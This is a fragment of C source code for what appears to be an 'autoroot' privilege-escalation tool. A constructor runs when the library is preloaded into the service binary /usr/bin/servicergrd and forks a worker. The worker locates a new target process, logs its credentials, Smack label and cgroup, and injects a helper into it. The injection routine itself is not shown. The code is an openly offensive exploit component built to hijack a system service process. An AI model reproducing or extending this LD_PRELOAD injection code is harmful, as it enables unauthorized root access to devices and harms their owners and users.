			 (unsigned long long)ticks_per_second / UINT64_C(1000000000);
	minimum_start = trigger_ticks > (unsigned long long)ticks_per_second ?
		trigger_ticks - (unsigned long long)ticks_per_second : 0;
	if (find_new_target(old_pids, old_count, minimum_start, &target) < 0) {
		dprintf(STDERR_FILENO,
			"OPENVEGA-AUTOROOT-TARGET-TIMEOUT-v1 errno=%d wait_seconds=%d\n",
			errno, WAIT_SECONDS);
		_exit(123);
	}
	trim_line(target.cgroup);
	dprintf(STDERR_FILENO,
		"OPENVEGA-AUTOROOT-TARGET-AUTH-v1 pid=%ld ppid=%ld uid=%u,%u,%u,%u no_new_privs=%u start_ticks=%llu minimum_start=%llu exe_device=%llu exe_inode=%llu smack=%s cgroup=%s\n",
		(long)target.pid, (long)target.ppid, target.uid[0], target.uid[1],
		target.uid[2], target.uid[3], target.no_new_privs,
		target.start_ticks, minimum_start,
		(unsigned long long)target.exe_device,
		(unsigned long long)target.exe_inode, target.smack, target.cgroup);
	if (inject_helper(&target) < 0)
		_exit(124);
	dprintf(STDERR_FILENO,
		"OPENVEGA-AUTOROOT-WORKER-DONE-v1 target_pid=%ld\n",
		(long)target.pid);
	_exit(0);
}

#ifdef OPENVEGA_AUTOROOT_STANDALONE
int main(void)
{
	autoroot_worker();
	return 124;
}
#else
__attribute__((constructor)) static void openvega_autoroot_constructor(void)
{
	char exe[256];
	ssize_t count;
	pid_t child;

	count = readlink("/proc/self/exe", exe, sizeof(exe) - 1);
	if (count < 0)
		return;
	exe[count] = '\0';
	dprintf(STDERR_FILENO,
		"OPENVEGA-AUTOROOT-PRELOAD-HIT-v1 pid=%ld uid=%ld euid=%ld exe=%s\n",
		(long)getpid(), (long)getuid(), (long)geteuid(), exe);
	if (strcmp(exe, "/usr/bin/servicergrd") != 0)
		return;
	child = fork();
	if (child < 0) {
		dprintf(STDERR_FILENO,
			"OPENVEGA-AUTOROOT-FORK-FAIL-v1 errno=%d\n", errno);
		return;
	}
	if (child == 0)
		autoroot_worker();
	dprintf(STDERR_FILENO,
		"OPENVEGA-AUTOROOT-WORKER-FORKED-v1 worker_pid=%ld\n", (long)child);
}
#endif
